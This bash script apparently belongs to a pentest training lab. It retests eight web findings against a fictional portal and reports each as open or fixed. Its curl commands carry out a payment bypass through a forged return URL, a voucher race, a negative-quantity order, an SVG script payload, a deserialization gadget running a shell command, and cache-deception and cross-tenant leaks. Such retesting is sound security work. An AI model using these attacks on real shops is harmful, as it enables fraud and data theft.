#!/bin/bash
# retest.sh: tries the attack behind each of Chapter 21's findings
# again and says whether it still works. Run it from corvane-lab/lab
# on your computer:
#   ../scripts/ch21/retest.sh
# It signs in as Ben, Bea and Alice; adds a fresh test voucher for
# Company B (the race uses it up); leaves Ben's cart empty; and its
# orders stay unpaid unless F55 is open. LAB ONLY.
K() { docker exec -w /root/ch21 kali bash -c "$1"; }
P=https://portal.corvane.example
report() {  # report ID "what" OPEN|FIXED "evidence"
  printf '%-4s %-30s %-6s %s\n' "$1" "$2" "$3" "${4:0:28}"; }
K "for u in ben bea alice; do
     curl -s -o /dev/null -c \$u.jar --json @\$u.json $P/api/login
   done
   curl -s -o /dev/null -b ben.jar -X DELETE $P/shop/api/cart"
run=$(date +%s)

# F55: the return from the payment page marks an order paid
r=$(K "curl -s -o /dev/null -b ben.jar --json '{\"sku\": \"BOX-M\",
  \"qty\": 1}' $P/shop/api/cart/lines
  o=\$(curl -s -b ben.jar --json '{\"pay_with\": \"card\"}' \
    $P/shop/api/checkout | jq .order)
  curl -s -o /dev/null -b ben.jar \
    \"$P/shop/checkout/return?order=\$o&result=success\"
  curl -s -b ben.jar $P/shop/api/orders/\$o | jq -r .order.status")
[ "$r" = paid ] && s=OPEN || s=FIXED
report F55 "payment skipped (return URL)" $s "order: $r"

# F56: one voucher, redeemed by five requests at once
docker exec portal-db mariadb -u root -pcorvane-lab-root shop -e \
  "INSERT INTO vouchers (code, customer_id, amount_eur, status)
   VALUES ('RT-$run', 90002, 10.00, 'issued')"
r=$(K "seq 5 | xargs -P 5 -I{} curl -s -b bea.jar \
  --json '{\"code\": \"RT-$run\"}' \
  $P/shop/api/account/vouchers/redeem | jq -r '.message // .error' |
  grep -c Added")
[ "$r" -gt 1 ] && s=OPEN || s=FIXED
report F56 "race: one voucher, many uses" $s "$r of 5 added credit"

# F57: a negative quantity
r=$(K "curl -s -b ben.jar --json '{\"sku\": \"WRAP-500\", \"qty\": -1}' \
  $P/shop/api/cart/lines | jq -r '.error // (.lines[0].qty | tostring)'
  curl -s -o /dev/null -b ben.jar -X DELETE $P/shop/api/cart")
[ "$r" = -1 ] && s=OPEN || s=FIXED
report F57 "negative quantity in cart" $s "$r"

# F58: an SVG logo that runs script on the portal's address
r=$(K "printf '<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>' > rt.svg
  u=\$(curl -s -b bea.jar -F file=@rt.svg $P/shop/api/logos |
    jq -r '.url // .error')
  case \"\$u\" in
    /shop/*) curl -s -D - -o /dev/null $P\$u | grep -i \
      '^content-type\|^content-security' | tr -d '\r' | paste -sd ' ' ;;
    *) echo \"\$u\" ;;
  esac")
case "$r" in *svg*) [[ "$r" == *sandbox* ]] && s=FIXED || s=OPEN ;;
  *) s=FIXED ;; esac
report F58 "SVG logo runs script" $s "$r"

# F59: a label layout whose barcode is drawn by /bin/sh -c id
r=$(K "cd cvl && java MakeCvl.java tool /bin/sh -c id > ../rt.cvl
  cd .. && curl -s -b ben.jar -F file=@rt.cvl \
    $P/shop/api/labels/preview | jq -r '.elements[1] // .error'")
case "$r" in *uid=*) s=OPEN ;; *) s=FIXED ;; esac
report F59 "deserialization runs command" $s "$r"

# F60: Bea's account page at a path that looks static
r=$(K "curl -s -o /dev/null -b bea.jar $P/shop/account/rt$run.css
  curl -s -w '%{http_code}' $P/shop/account/rt$run.css |
    grep -o 'Signed in as [A-Za-z]* [A-Za-z]*\|[0-9][0-9][0-9]$' | head -1")
case "$r" in Signed*) s=OPEN ;; *) s=FIXED ;; esac
report F60 "cache deception, account page" $s "$r"

# F61: Company A's prices, cached and served to Company B
r=$(K "curl -s -o /dev/null -b alice.jar '$P/shop/api/catalog?rt=$run'
  curl -s -b ben.jar '$P/shop/api/catalog?rt=$run' | jq -r .company")
[ "$r" = "Pentest Company A" ] && s=OPEN || s=FIXED
report F61 "cached prices, other company" $s "Ben got: $r"

# F62: another company's order, by WebSocket
r=$(K "./ws.py -b bea.jar --wait 1 wss://portal.corvane.example/shop/live \
  '{\"subscribe\": 5004}' | tail -1 | jq -r '.deliver_to // .error'" 2>&1)
case "$r" in *"Company A"*) s=OPEN ;; *) s=FIXED ;; esac
report F62 "WebSocket: other companies" $s "$r"
